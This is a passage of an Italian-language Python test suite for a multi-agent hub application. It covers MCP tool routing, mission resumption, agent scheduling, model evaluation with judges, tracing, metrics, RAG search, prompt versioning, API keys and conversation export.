        hub = mock.Mock()
        hub.say_to_agent_now.return_value = {"text": "ciao"}
        result = mcp_server.call_tool(
            store, hub, "invia_a_agente", {"agente": "Dora", "testo": "salve"}
        )
        self.assertEqual(result["content"][0]["text"], "ciao")

    def test_an_unknown_agent_is_an_error(self):
        store = mock.Mock()
        store.agent.return_value = None
        store.agents.return_value = []
        result = mcp_server.call_tool(
            store, None, "invia_a_agente", {"agente": "Nessuno", "testo": "x"}
        )
        self.assertTrue(result["isError"])

    def test_search_returns_snippets(self):
        store = mock.Mock()
        store.search_messages.return_value = [
            {"author": "Dora", "thread": "agent:a", "snippet": "errore chiave qui"}
        ]
        result = mcp_server.call_tool(store, None, "cerca_conversazioni", {"query": "errore"})
        self.assertIn("errore chiave qui", result["content"][0]["text"])


class TestMcpHttp(ServerCase):
    """Le rotte MCP viste da un browser vero."""

    def test_status_reports_the_endpoint_and_tools(self):
        status, body = self.call("GET", "/api/mcp/status")
        self.assertEqual(status, 200)
        self.assertTrue(body["enabled"])
        self.assertTrue(body["url"].endswith("/api/mcp/rpc"))
        self.assertIn("elenca_agenti", body["tools"])

    def test_rpc_lists_the_tools(self):
        status, body = self.call(
            "POST",
            "/api/mcp/rpc",
            {"jsonrpc": "2.0", "id": 1, "method": "tools/list", "params": {}},
        )
        self.assertEqual(status, 200)
        self.assertEqual(len(body["result"]["tools"]), 5)

    def test_rpc_describes_the_agents(self):
        self.server_module.STORE.add_agent(
            name="Dora", kind="api", provider="p", model="m", role="rivede il codice"
        )
        status, body = self.call(
            "POST",
            "/api/mcp/rpc",
            {
                "jsonrpc": "2.0",
                "id": 2,
                "method": "tools/call",
                "params": {"name": "elenca_agenti", "arguments": {}},
            },
        )
        self.assertEqual(status, 200)
        text = body["result"]["content"][0]["text"]
        self.assertIn("Dora", text)
        self.assertIn("rivede il codice", text)

    def test_rpc_routes_to_an_agent(self):
        agent = self.server_module.STORE.add_agent(name="Dora", kind="api", provider="p", model="m")
        with mock.patch.object(
            self.server_module.HUB,
            "say_to_agent_now",
            return_value={"text": "ciao da Dora"},
        ):
            status, body = self.call(
                "POST",
                "/api/mcp/rpc",
                {
                    "jsonrpc": "2.0",
                    "id": 3,
                    "method": "tools/call",
                    "params": {
                        "name": "invia_a_agente",
                        "arguments": {"agente": agent["id"], "testo": "salve"},
                    },
                },
            )
        self.assertEqual(status, 200)
        self.assertEqual(body["result"]["content"][0]["text"], "ciao da Dora")

    def test_an_unknown_tool_is_a_json_rpc_error(self):
        status, body = self.call(
            "POST",
            "/api/mcp/rpc",
            {
                "jsonrpc": "2.0",
                "id": 4,
                "method": "tools/call",
                "params": {"name": "boh", "arguments": {}},
            },
        )
        self.assertEqual(status, 200)
        self.assertEqual(body["error"]["code"], -32602)

    def test_the_server_can_be_switched_off(self):
        self.server_module.STORE.set_setting("mcp_server", False)
        try:
            status, body = self.call(
                "POST",
                "/api/mcp/rpc",
                {"jsonrpc": "2.0", "id": 5, "method": "tools/list", "params": {}},
            )
        finally:
            self.server_module.STORE.set_setting("mcp_server", True)
        self.assertEqual(status, 200)
        self.assertEqual(body["error"]["code"], -32000)


# ------------------------------------------------- ripresa dopo riavvio


class TestMissionResume(HubCase):
    """Una missione interrotta da un riavvio riparte dallo stesso filo."""

    def _half_done(self):
        boss = self.store.add_agent(
            name="Capo", kind="api", provider="deepseek", model="deepseek-chat"
        )
        thread = "mission:" + "a" * 12
        self.store.add_message(
            thread, "system", "Missione", "Missione affidata a Capo: sistemare il tetto"
        )
        self.store.add_message(thread, "system", "Missione", "Mossa 1: creato l'agente Muratore")
        return boss, thread

    def test_a_thread_without_its_last_line_is_an_interrupted_mission(self):
        self._half_done()
        interrotte = mission_module.interrupted(self.store)
        self.assertEqual(len(interrotte), 1)
        self.assertEqual(interrotte[0]["boss"], "Capo")
        self.assertEqual(interrotte[0]["objective"], "sistemare il tetto")

    def test_a_closed_mission_is_not_offered_again(self):
        _, thread = self._half_done()
        self.store.add_message(thread, "system", "Missione", "Missione chiusa: obiettivo raggiunto")
        self.assertEqual(mission_module.interrupted(self.store), [])

    def test_resuming_keeps_the_same_thread_and_the_work_already_done(self):
        self.install(
            FakeProvider(
                reply=lambda a, m: 'va bene\n\n```hub\n[{"azione": "fine", "motivo": "fatto"}]\n```'
            )
        )
        _, thread = self._half_done()
        outcome = mission_module.resume(self.store, self.hub, self.events.append, "a" * 12)
        self.assertEqual(outcome.get("thread"), thread)
        self.assertTrue(
            _wait_for(
                lambda: any(
                    "ripresa dopo un'interruzione" in (m["text"] or "")
                    for m in self.store.messages(thread)
                )
            )
        )
        self.assertTrue(
            _wait_for(
                lambda: any(
                    (m["text"] or "").startswith("Missione chiusa")
                    for m in self.store.messages(thread)
                ),
                20,
            )
        )
        self.assertTrue(
            any(
                "creato l'agente Muratore" in (m["text"] or "") for m in self.store.messages(thread)
            )
        )

    def test_a_mission_whose_boss_is_gone_says_so(self):
        boss, _ = self._half_done()
        self.store.update_agent(boss["id"], enabled=0)
        outcome = mission_module.resume(self.store, self.hub, self.events.append, "a" * 12)
        self.assertIn("Capo", outcome["error"])

    def test_an_unknown_mission_is_refused(self):
        self.assertIn(
            "error",
            mission_module.resume(self.store, self.hub, self.events.append, "f" * 12),
        )


# ------------------------------------------------------ agenti su orario


class TestSchedule(unittest.TestCase):
    """Il calcolo dell'ora: la parte che, se sbaglia, sbaglia in silenzio."""

    def test_a_daily_time_lands_today_if_it_has_not_passed(self):
        now = time.mktime((2026, 9, 20, 7, 0, 0, 0, 0, -1))
        when = schedule_module.next_daily(8, 30, now)
        self.assertEqual(time.localtime(when)[3:5], (8, 30))
        self.assertEqual(time.localtime(when)[2], 20)

    def test_a_daily_time_already_past_lands_tomorrow(self):
        now = time.mktime((2026, 9, 20, 9, 0, 0, 0, 0, -1))
        when = schedule_module.next_daily(8, 30, now)
        self.assertEqual(time.localtime(when)[2], 21)

    def test_an_interval_is_counted_from_now(self):
        now = 1_000_000.0
        self.assertEqual(schedule_module.next_run({"everyMin": 30}, now), now + 1800)

    def test_a_nonsense_clock_falls_back_to_the_interval(self):
        now = 1_000_000.0
        self.assertEqual(
            schedule_module.next_run({"atHhmm": "25:99", "everyMin": 10}, now),
            now + 600,
        )

    def test_nothing_set_means_never(self):
        self.assertEqual(schedule_module.next_run({}, 1_000_000.0), 0.0)

    def test_it_says_in_words_what_it_will_do(self):
        self.assertEqual(schedule_module.describe({"atHhmm": "08:05"}), "ogni giorno alle 08:05")
        self.assertEqual(schedule_module.describe({"everyMin": 120}), "ogni 2 ore")
        self.assertEqual(schedule_module.describe({"everyMin": 15}), "ogni 15 minuti")


class TestScheduleInWork(HubCase):
    """Chi parte da solo passa dai permessi come chiunque altro."""

    def setUp(self):
        super().setUp()
        self.scheduler = schedule_module.Scheduler(self.store, self.hub, self.events.append)

    def test_only_what_is_due_starts(self):
        self.install(FakeProvider())
        agent = self.store.add_agent(name="Sveglia")
        presto = self.store.add_schedule(agent["id"], "com'e' andata?", 10)
        self.store.update_schedule(presto["id"], nextRun=time.time() + 600)
        self.assertEqual(self.scheduler.due(), [])

        tardi = self.store.add_schedule(agent["id"], "riassumi", 10)
        self.store.update_schedule(tardi["id"], nextRun=time.time() - 5)
        self.assertEqual([r["id"] for r in self.scheduler.due()], [tardi["id"]])

    def test_a_due_schedule_asks_the_agent_and_books_the_next_one(self):
        self.install(FakeProvider())
        agent = self.store.add_agent(name="Sveglia")
        row = self.store.add_schedule(agent["id"], "riassumi la giornata", 30)
        self.store.update_schedule(row["id"], nextRun=time.time() - 1)
        self.assertEqual(self.scheduler.once(), ["partito"])
        thread = "agent:" + agent["id"]
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        after = self.store.schedule(row["id"])
        self.assertGreater(after["nextRun"], time.time())
        self.assertEqual(after["lastWhy"], "partito")

    def test_with_the_brake_on_nobody_starts_and_the_reason_is_kept(self):
        self.install(FakeProvider())
        self.store.set_setting("pausa", True)
        agent = self.store.add_agent(name="Sveglia")
        row = self.store.add_schedule(agent["id"], "riassumi", 30)
        self.store.update_schedule(row["id"], nextRun=time.time() - 1)
        self.scheduler.once()
        self.assertIn("freno", self.store.schedule(row["id"])["lastWhy"])
        self.assertEqual(self.store.messages("agent:" + agent["id"]), [])

    def test_a_deleted_agent_does_not_make_the_clock_stop(self):
        agent = self.store.add_agent(name="Sparito")
        row = self.store.add_schedule(agent["id"], "ci sei?", 30)
        self.store.update_schedule(row["id"], nextRun=time.time() - 1)
        self.store.delete_agent(agent["id"])
        self.assertEqual(self.scheduler.once(), ["agente mancante o spento"])
        self.assertGreater(self.store.schedule(row["id"])["nextRun"], time.time())

    def test_missed_runs_while_the_program_was_off_are_not_piled_up(self):
        agent = self.store.add_agent(name="Sveglia")
        row = self.store.add_schedule(agent["id"], "riassumi", 30)
        self.store.update_schedule(row["id"], nextRun=time.time() - 86400)
        self.scheduler.plan_all()
        self.assertGreater(self.store.schedule(row["id"])["nextRun"], time.time())


# ------------------------------------------------------- prove di valutazione


class TestEvaluate(HubCase):
    """Gli stessi compiti, piu' modelli, e i numeri che ne escono."""

    def _file(self, righe: list[dict]) -> Path:
        folder = Path(tempfile.mkdtemp())
        path = folder / "valutazione.jsonl"
        path.write_text(
            "\n".join(json.dumps(r, ensure_ascii=False) for r in righe),
            encoding="utf-8",
        )
        return path

    def test_the_tasks_come_from_the_exported_file(self):
        path = self._file([{"compito": "primo"}, {"compito": "secondo"}, {"non": "un compito"}])
        self.assertEqual(evaluate_module.load_tasks(path, 10), ["primo", "secondo"])

    def test_a_missing_file_is_not_a_crash(self):
        self.assertEqual(evaluate_module.load_tasks(Path("/non/ci/sono"), 5), [])

    def test_only_the_last_ones_are_taken(self):
        path = self._file([{"compito": str(n)} for n in range(10)])
        self.assertEqual(evaluate_module.load_tasks(path, 3), ["7", "8", "9"])

    def test_without_tasks_nothing_starts(self):
        agent = self.store.add_agent(name="Uno")
        self.assertIn(
            "error",
            evaluate_module.start(self.store, self.hub, self.events.append, [], [agent]),
        )

    def test_without_agents_nothing_starts(self):
        self.assertIn(
            "error",
            evaluate_module.start(self.store, self.hub, self.events.append, ["un compito"], []),
        )

    def test_every_agent_does_every_task_and_the_table_adds_up(self):
        self.install(FakeProvider())
        uno = self.store.add_agent(
            name="Uno", kind="api", provider="deepseek", model="deepseek-chat"
        )
        due = self.store.add_agent(
            name="Due", kind="api", provider="deepseek", model="deepseek-reasoner"
        )
        out = evaluate_module.start(
            self.store,
            self.hub,
            self.events.append,
            ["compito a", "compito b"],
            [uno, due],
        )
        self.assertTrue(
            _wait_for(
                lambda: (self.store.evaluation(out["evaluationId"]) or {}).get("state") == "finita",
                20,
            )
        )
        row = self.store.evaluation(out["evaluationId"])
        self.assertEqual(len(row["results"]), 4)
        table = evaluate_module.summarise(row["results"])
        self.assertEqual(sorted(r["agent"] for r in table), ["Due", "Uno"])
        self.assertTrue(all(r["answered"] == 2 for r in table))

    def test_a_silent_model_is_counted_as_failed_not_as_free(self):
        self.install(FakeProvider(fail="servizio giu'"))
        agent = self.store.add_agent(
            name="Muto", kind="api", provider="deepseek", model="deepseek-chat"
        )
        out = evaluate_module.start(
            self.store, self.hub, self.events.append, ["compito a"], [agent]
        )
        self.assertTrue(
            _wait_for(
                lambda: (self.store.evaluation(out["evaluationId"]) or {}).get("state") == "finita",
                20,
            )
        )
        table = evaluate_module.summarise(self.store.evaluation(out["evaluationId"])["results"])
        self.assertEqual(table[0]["failed"], 1)
        self.assertEqual(table[0]["answered"], 0)


class TestEvalQuality(HubCase):
    """Un giudice che da' un punteggio, e una persona che lo corregge."""

    def test_the_grade_parser_reads_the_number(self):
        self.assertEqual(evaluate_module.parse_grade("8/10 ottimo")["score"], 8.0)
        self.assertEqual(evaluate_module.parse_grade("7 - buona")["score"], 7.0)
        self.assertIsNone(evaluate_module.parse_grade("non saprei")["score"])

    def test_a_judge_scores_each_answer(self):
        def reply(agent, _messages):
            if agent["name"] == "Giudice":
                return "8 - buona, ma manca un dettaglio"
            return "una risposta utile"

        self.install(FakeProvider(reply=reply))
        worker = self.store.add_agent(name="Operaio", kind="api", provider="deepseek", model="m")
        judge = self.store.add_agent(name="Giudice", kind="api", provider="deepseek", model="j")
        out = evaluate_module.start(
            self.store,
            self.hub,
            self.events.append,
            ["compito a"],
            [worker],
            judge=judge,
            criteria="sii utile",
        )
        self.assertTrue(
            _wait_for(
                lambda: (self.store.evaluation(out["evaluationId"]) or {}).get("state") == "finita",
                20,
            )
        )
        results = self.store.evaluation(out["evaluationId"])["results"]
        self.assertEqual(len(results), 1)
        self.assertEqual(results[0]["score"], 8.0)
        self.assertEqual(results[0]["judge"], "Giudice")

    def test_summarise_includes_the_average_score(self):
        rows = [
            {
                "agent": "A",
                "model": "m",
                "answered": True,
                "ms": 100,
                "costUsd": 0.01,
                "score": 8,
            },
            {
                "agent": "A",
                "model": "m",
                "answered": True,
                "ms": 200,
                "costUsd": 0.02,
                "score": 6,
            },
        ]
        table = evaluate_module.summarise(rows)
        self.assertEqual(table[0]["scoreAvg"], 7.0)
        self.assertEqual(table[0]["graded"], 2)

    def test_a_human_can_annotate_a_result(self):
        self.install(FakeProvider())
        agent = self.store.add_agent(name="Uno", kind="api", provider="deepseek", model="m")
        out = evaluate_module.start(
            self.store, self.hub, self.events.append, ["compito a"], [agent]
        )
        self.assertTrue(
            _wait_for(
                lambda: (self.store.evaluation(out["evaluationId"]) or {}).get("state") == "finita",
                20,
            )
        )
        updated = self.store.annotate_evaluation(out["evaluationId"], 0, 6, "cosi' cosi'")
        self.assertEqual(updated["results"][0]["humanScore"], 6)
        self.assertEqual(updated["results"][0]["humanComment"], "cosi' cosi'")


class TestEvalDatasets(HubCase):
    """Una raccolta di compiti con la sua rubrica, per rifare la prova."""

    def test_a_dataset_holds_tasks_and_criteria(self):
        ds = self.store.add_eval_dataset(
            "Supporto", ["compito a", "compito b"], criteria="sii cortese"
        )
        self.assertEqual(ds["tasks"], ["compito a", "compito b"])
        self.assertEqual(ds["criteria"], "sii cortese")

    def test_blank_tasks_are_dropped(self):
        ds = self.store.add_eval_dataset("N", ["a", "", "   "])
        self.assertEqual(ds["tasks"], ["a"])

    def test_datasets_are_isolated_per_owner(self):
        self.store.add_eval_dataset("Mio", ["a"], owner="alice")
        self.store.add_eval_dataset("Suo", ["b"], owner="bob")
        self.assertEqual([d["name"] for d in self.store.eval_datasets("alice")], ["Mio"])
        self.assertEqual(len(self.store.eval_datasets()), 2)

    def test_a_dataset_can_be_updated_and_deleted(self):
        ds = self.store.add_eval_dataset("N", ["a"])
        changed = self.store.update_eval_dataset(ds["id"], name="M", tasks=["a", "b"])
        self.assertEqual(changed["name"], "M")
        self.assertEqual(changed["tasks"], ["a", "b"])
        self.assertTrue(self.store.delete_eval_dataset(ds["id"]))
        self.assertIsNone(self.store.eval_dataset(ds["id"]))


class TestTracing(HubCase):
    """Una traccia ad albero: il lavoro di un turno, passo per passo."""

    def test_a_span_holds_its_fields(self):
        span = self.store.add_span(
            trace_id="t1",
            kind="modello",
            name="Dora",
            agent={"id": "a1", "name": "Dora", "model": "m"},
            tokens_in=100,
            tokens_out=50,
            ms=120,
            cost_usd=0.01,
            output="ciao",
        )
        self.assertEqual(span["kind"], "modello")
        self.assertEqual(span["tokensIn"], 100)
        self.assertEqual(span["tokensOut"], 50)
        self.assertEqual(span["costUsd"], 0.01)

    def test_spans_for_trace_returns_the_whole_tree(self):
        self.store.add_span(trace_id="t1", span_id="t1", kind="traccia", name="Dora")
        self.store.add_span(trace_id="t1", parent_id="t1", kind="modello", name="Dora")
        self.store.add_span(trace_id="t1", parent_id="t1", kind="comandi", name="comandi")
        spans = self.store.spans_for_trace("t1")
        self.assertEqual(len(spans), 3)
        self.assertIn("traccia", [s["kind"] for s in spans])

    def test_traces_summarises_span_count_and_cost(self):
        self.store.add_span(trace_id="t1", span_id="t1", kind="traccia", name="Dora")
        self.store.add_span(
            trace_id="t1", parent_id="t1", kind="modello", name="Dora", cost_usd=0.02
        )
        self.store.add_span(
            trace_id="t1", parent_id="t1", kind="modello", name="Dora", cost_usd=0.03
        )
        traces = self.store.traces()
        self.assertEqual(len(traces), 1)
        self.assertEqual(traces[0]["spans"], 3)
        self.assertEqual(round(traces[0]["costUsd"], 6), 0.05)

    def test_a_real_turn_leaves_a_trace(self):
        fake = self.install(FakeProvider())
        agent = self.store.add_agent(name="Dora", kind="api", provider="deepseek", model="m")
        out = self.hub.say_to_agent(agent["id"], "ciao")
        self.assertTrue(_wait_for(lambda: len(fake.calls) == 1, 5))
        self.assertTrue(
            _wait_for(
                lambda: any(
                    s["kind"] == "modello" for s in self.store.spans_for_trace(out["jobId"])
                ),
                5,
            )
        )
        kinds = [s["kind"] for s in self.store.spans_for_trace(out["jobId"])]
        self.assertIn("traccia", kinds)
        self.assertIn("modello", kinds)


class TestMetrics(HubCase):
    """La salute del lavoro in un colpo: costo, latenza, qualita' ed errori."""

    def _reply(self, agent_id: str, name: str, cost: float, ms: int) -> None:
        self.store.add_message(
            "agent:" + agent_id,
            "agent",
            name,
            "risposta",
            agent_id=agent_id,
            cost_usd=cost,
            ms=ms,
        )

    def test_metrics_summarises_cost_and_latency(self):
        agent = self.store.add_agent(name="Dora", provider="deepseek", model="m")
        self._reply(agent["id"], "Dora", 0.01, 100)
        self._reply(agent["id"], "Dora", 0.02, 300)
        m = self.store.metrics()
        self.assertEqual(m["summary"]["replies"], 2)
        self.assertEqual(round(m["summary"]["costUsd"], 6), 0.03)
        self.assertEqual(m["summary"]["msAvg"], 200)
        self.assertEqual(m["byModel"][0]["model"], "m")
        self.assertEqual(m["byModel"][0]["replies"], 2)
        self.assertEqual(m["byModel"][0]["msAvg"], 200)

    def test_metrics_reports_errors_from_spans(self):
        self.store.add_span(trace_id="t", span_id="t", kind="traccia", name="Dora")
        self.store.add_span(trace_id="t", parent_id="t", kind="modello", name="Dora")
        self.store.add_span(
            trace_id="t",
            parent_id="t",
            kind="modello",
            name="Dora",
            error="servizio giu'",
        )
        m = self.store.metrics()
        self.assertEqual(m["errors"]["total"], 2)
        self.assertEqual(m["errors"]["errored"], 1)
        self.assertEqual(m["errors"]["rate"], 0.5)

    def test_metrics_collects_quality_from_evaluations(self):
        ev = self.store.add_evaluation(1, ["Dora"])
        self.store.update_evaluation(
            ev["id"],
            [
                {"agent": "Dora", "answered": True, "score": 8, "ms": 10, "costUsd": 0},
                {"agent": "Dora", "answered": True, "score": 6, "ms": 20, "costUsd": 0},
            ],
            "finita",
        )
        m = self.store.metrics()
        self.assertEqual(m["quality"][0]["agent"], "Dora")
        self.assertEqual(m["quality"][0]["scoreAvg"], 7.0)
        self.assertEqual(m["qualityAvg"], 7.0)

    def test_latency_guard_warns_once_and_respects_the_threshold(self):
        guard = alert_module.LatencyGuard(quiet=60)
        seen = []
        self.assertIsNone(guard.check(seen.append, 100, 500))
        first = guard.check(seen.append, 600, 500)
        self.assertEqual(first["tipo"], "latenza")
        self.assertIsNone(guard.check(seen.append, 700, 500))
        self.assertEqual(len(seen), 1)

    def test_error_rate_guard_warns_once_and_respects_the_threshold(self):
        guard = alert_module.ErrorRateGuard(quiet=60)
        seen = []
        self.assertIsNone(guard.check(seen.append, 0.5, 60))
        first = guard.check(seen.append, 0.7, 60)
        self.assertEqual(first["tipo"], "errori")
        self.assertIsNone(guard.check(seen.append, 0.9, 60))
        self.assertEqual(len(seen), 1)


class TestKnowledgeRag(unittest.TestCase):
    """Ricerca vettoriale, ibrida e rerank sopra la conoscenza."""

    def setUp(self):
        self.store = _temp_store()

    def test_embeddings_are_bounded_and_self_similar(self):
        a = embeddings_module.embed("database vettoriale")
        self.assertIsNotNone(a)
        self.assertAlmostEqual(embeddings_module.cosine(a, a), 1.0, places=4)

    def test_vector_search_finds_fuzzy_matches(self):
        self.store.knowledge.ingest("Guida", "il database vettoriale sta su qdrant")
        hits = self.store.knowledge.search("databases", k=5, mode="vettore")
        self.assertTrue(hits)
        self.assertEqual(hits[0]["method"], "vettore")

    def test_hybrid_marks_a_hit_matching_both_ways(self):
        self.store.knowledge.ingest("Guida", "la chiave di deepseek sta nel pannello")
        hits = self.store.knowledge.search("chiave deepseek", k=5)
        self.assertTrue(hits)
        self.assertEqual(hits[0]["method"], "ibrida")

    def test_rerank_puts_the_most_covering_chunk_first(self):
        a = {"source": "A", "text": "chiave segreta del server", "score": 0}
        b = {"source": "B", "text": "chiave", "score": 1}
        reranked = self.store.knowledge.rerank("chiave del server", [b, a], k=2)
        self.assertEqual(reranked[0]["source"], "A")

    def test_full_context_returns_every_document(self):
        self.store.knowledge.ingest("A", "primo documento con un contenuto utile")
        self.store.knowledge.ingest("B", "secondo documento del tutto diverso")
        block = self.store.knowledge.full_context()
        self.assertIn("tutti i documenti", block)
        self.assertIn("primo", block)
        self.assertIn("secondo", block)


class TestPromptVersioning(unittest.TestCase):
    """Versioni, deploy e metriche dei prompt riusabili."""

    def setUp(self):
        self.store = _temp_store()

    def test_a_prompt_starts_with_version_one_deployed(self):
        p = self.store.add_prompt("revisione", "rivedi questo codice")
        versions = self.store.prompt_versions(p["id"])
        self.assertEqual(len(versions), 1)
        self.assertEqual(versions[0]["version"], 1)
        self.assertTrue(versions[0]["deployed"])

    def test_saving_a_new_version_deploys_it_and_keeps_history(self):
        p = self.store.add_prompt("revisione", "versione uno")
        self.store.save_prompt_version(p["id"], "versione due")
        versions = self.store.prompt_versions(p["id"])
        self.assertEqual(len(versions), 2)
        self.assertEqual(versions[0]["version"], 2)
        self.assertTrue(versions[0]["deployed"])
        self.assertEqual(self.store.prompt(p["id"])["text"], "versione due")

    def test_rolling_back_to_an_old_version_deploys_it(self):
        p = self.store.add_prompt("revisione", "uno")
        self.store.save_prompt_version(p["id"], "due")
        self.assertTrue(self.store.deploy_prompt_version(p["id"], 1))
        self.assertEqual(self.store.prompt(p["id"])["text"], "uno")
        self.assertEqual(self.store.deployed_version(p["id"])["version"], 1)

    def test_metrics_aggregate_runs_by_version(self):
        p = self.store.add_prompt("revisione", "uno")
        self.store.save_prompt_version(p["id"], "due")
        self.store.add_prompt_run(p["id"], 1, "m", 100, 10, 5, 0.01)
        self.store.add_prompt_run(p["id"], 1, "m", 300, 20, 15, 0.03)
        self.store.add_prompt_run(p["id"], 2, "m", 200, 30, 25, 0.02)
        by_version = {m["version"]: m for m in self.store.prompt_metrics(p["id"])}
        self.assertEqual(by_version[1]["runs"], 2)
        self.assertEqual(by_version[1]["avgMs"], 200)
        self.assertAlmostEqual(by_version[1]["costUsd"], 0.04, places=4)
        self.assertEqual(by_version[2]["runs"], 1)

    def test_deleting_a_prompt_removes_versions_and_runs(self):
        p = self.store.add_prompt("revisione", "uno")
        self.store.save_prompt_version(p["id"], "due")
        self.store.add_prompt_run(p["id"], 1, "m", 100, 10, 5, 0.01)
        self.assertTrue(self.store.delete_prompt(p["id"]))
        self.assertEqual(self.store.prompt_versions(p["id"]), [])
        self.assertEqual(self.store.prompt_metrics(p["id"]), [])


class TestApiKeys(unittest.TestCase):
    """Le chiavi API per utente, con i loro scope."""

    def setUp(self):
        self.store = _temp_store()

    def test_a_key_resolves_by_token_hash_and_holds_scopes(self):
        key = self.store.add_api_key("u1", "bot", auth.hash_token("secret-token"), ["read"])
        self.assertEqual(key["scopes"], ["read"])
        row = self.store.api_key_by_token_hash(auth.hash_token("secret-token"))
        self.assertEqual(row["user_id"], "u1")
        self.assertNotIn("secret-token", json.dumps(row))

    def test_deleting_a_user_removes_its_keys(self):
        user = self.store.add_user("alice", auth.hash_password("pw"), "operator")
        self.store.add_api_key(user["id"], "bot", auth.hash_token("tok"), ["all"])
        self.assertEqual(len(self.store.api_keys(user["id"])), 1)
        self.store.delete_user(user["id"])
        self.assertEqual(self.store.api_keys(user["id"]), [])

    def test_touching_a_key_is_throttled(self):
        key = self.store.add_api_key("u1", "bot", auth.hash_token("tok"), ["all"])
        self.store.touch_api_key(key["id"])
        first = self.store.api_key(key["id"])["lastUsed"]
        time.sleep(0.02)
        self.store.touch_api_key(key["id"])
        second = self.store.api_key(key["id"])["lastUsed"]
        self.assertEqual(first, second)


class TestLabels(unittest.TestCase):
    """Pin e tag delle conversazioni."""

    def setUp(self):
        self.store = _temp_store()

    def test_a_label_pins_and_tags_a_resource(self):
        label = self.store.set_label("agent:1", pinned=True, tags=["importante"])
        self.assertTrue(label["pinned"])
        self.assertEqual(label["tags"], ["importante"])

    def test_setting_one_field_keeps_the_other(self):
        self.store.set_label("agent:1", pinned=True, tags=["a"])
        label = self.store.set_label("agent:1", pinned=False)
        self.assertFalse(label["pinned"])
        self.assertEqual(label["tags"], ["a"])

    def test_labels_list_every_resource(self):
        self.store.set_label("agent:1", pinned=True)
        self.store.set_label("room:2", tags=["x"])
        self.assertEqual(
            {label["resource"] for label in self.store.labels()}, {"agent:1", "room:2"}
        )

    def test_deleting_a_resource_removes_its_label(self):
        agent = self.store.add_agent(name="Pin")
        self.store.set_label("agent:" + agent["id"], pinned=True)
        self.store.delete_agent(agent["id"])
        self.assertIsNone(self.store.label("agent:" + agent["id"]))
        room = self.store.add_room("R")
        self.store.set_label("room:" + room["id"], tags=["x"])
        self.store.delete_room(room["id"])
        self.assertIsNone(self.store.label("room:" + room["id"]))


class TestConversationExport(unittest.TestCase):
    """Esportare le conversazioni in JSON o CSV, ripulite."""

    def setUp(self):
        self.store = _temp_store()

    def _exchange(self, question, answer):
        self.store.add_message("agent:1", "user", "Operatore", question)
        self.store.add_message("agent:1", "agent", "Dora", answer)

    def test_export_json_and_csv(self):
        self._exchange("domanda", "risposta abbastanza lunga")
        data = json.loads(datasets.conversation_export(self.store, fmt="json"))
        self.assertEqual(len(data), 2)
        csv_text = datasets.conversation_export(self.store, fmt="csv")
        self.assertIn("createdAt", csv_text.splitlines()[0])
        self.assertIn("domanda", csv_text)

    def test_export_strips_secrets(self):
        self._exchange("chiave", "il token e' sk-1234567890abcdef")
        payload = datasets.conversation_export(self.store, fmt="json")
        self.assertNotIn("sk-1234567890abcdef", payload)


class TestStt(unittest.TestCase):
    """La dettatura degrada con grazia quando il riconoscimento manca."""

    def test_listen_reports_when_unavailable(self):
        original = stt_module.available
        stt_module.available = lambda: False
        try:
            self.assertIn("error", stt_module.listen(timeout=0.05))
        finally:
            stt_module.available = original


class TestTemplates(unittest.TestCase):
    """Le variabili dinamiche nei prompt."""

    def test_known_variables_are_replaced(self):
        out = templates.render("sono {{AGENT_NAME}}, oggi {{CURRENT_DATE}}", {"AGENT_NAME": "Dora"})
        self.assertIn("Dora", out)
        self.assertNotIn("{{AGENT_NAME}}", out)
        self.assertNotIn("{{CURRENT_DATE}}", out)

    def test_unknown_variables_stay_put(self):
        self.assertEqual(templates.render("{{NON_ESISTE}}"), "{{NON_ESISTE}}")

    def test_context_overrides_defaults(self):
        self.assertEqual(templates.render("io {{USER_NAME}}", {"USER_NAME": "Alice"}), "io Alice")

    def test_variables_reach_the_identity(self):
        agent = {
            "name": "Dora",
            "role": "",
            "instructions": "io sono {{AGENT_NAME}}",
            "capabilities": [],
        }
        self.assertIn("io sono Dora", compose_identity(agent))


class TestStructured(unittest.TestCase):
    """Chiedere JSON e ritrovarlo nella risposta."""

    def test_parses_plain_json(self):
        self.assertEqual(structured.parse_json('{"a": 1}'), {"a": 1})

    def test_parses_fenced_json(self):
        self.assertEqual(structured.parse_json('prima\n```json\n{"b": 2}\n```\ndopo'), {"b": 2})

    def test_returns_none_for_garbage(self):
        self.assertIsNone(structured.parse_json("nessun json qui"))

    def test_schema_instruction_mentions_the_schema(self):
        out = structured.json_schema_instruction(
            {"type": "object", "properties": {"x": {"type": "string"}}}
        )
        self.assertIn("JSON", out)
        self.assertIn("x", out)

    def test_parses_the_first_object_among_many(self):
        self.assertEqual(structured.parse_json('opzioni: {"a": 1} oppure {"b": 2}'), {"a": 1})


class TestOpenApi(unittest.TestCase):
    """La scoperta degli strumenti da una specifica OpenAPI."""

    def test_parse_lists_operations(self):
        spec = {
            "paths": {
                "/users": {
                    "get": {
                        "operationId": "listUsers",
                        "summary": "elenco",
                        "parameters": [{"name": "q", "in": "query", "required": True}],
                    }
                }
            }
        }
        tools = openapi.parse(spec)
        self.assertEqual(len(tools), 1)
        self.assertEqual(tools[0]["name"], "listUsers")
        self.assertEqual(tools[0]["method"], "GET")
        self.assertEqual(tools[0]["parameters"][0]["name"], "q")

    def test_parse_ignores_what_is_not_an_operation(self):
        self.assertEqual(openapi.parse({"paths": {}}), [])
        self.assertEqual(openapi.parse({}), [])


# ------------------------------------------------------------- allegati


class TestAttachmentBlocks(unittest.TestCase):
    """Un'immagine viaggia come immagine, e chi non la sa leggere lo dice."""

    def _messages(self):
        return [
            {
                "role": "user",
                "content": [
                    {"text": "guarda qui", "cache": True},
                    {
                        "image": {
                            "mime": "image/png",
                            "data": "QUJD",
                            "name": "foto.png",
                        }
                    },
                ],
            }
        ]

    def test_the_text_form_names_the_attachment_instead_of_dropping_it(self):
        text = providers.text_of(self._messages()[0]["content"])
        self.assertIn("guarda qui", text)
        self.assertIn("foto.png", text)

    def test_anthropic_gets_a_real_image_block(self):
        shaped = providers._anthropic_messages(self._messages(), True)  # noqa: SLF001
        kinds = [b["type"] for b in shaped[0]["content"]]
        self.assertEqual(kinds, ["text", "image"])
        self.assertEqual(shaped[0]["content"][1]["source"]["media_type"], "image/png")
        self.assertEqual(shaped[0]["content"][0].get("cache_control"), {"type": "ephemeral"})

    def test_an_openai_message_without_images_stays_a_plain_string(self):
        plain = providers._openai_content(  # noqa: SLF001
            {"role": "user", "content": [{"text": "solo testo"}]}
        )
        self.assertEqual(plain, "solo testo")

    def test_an_openai_message_with_an_image_becomes_parts(self):
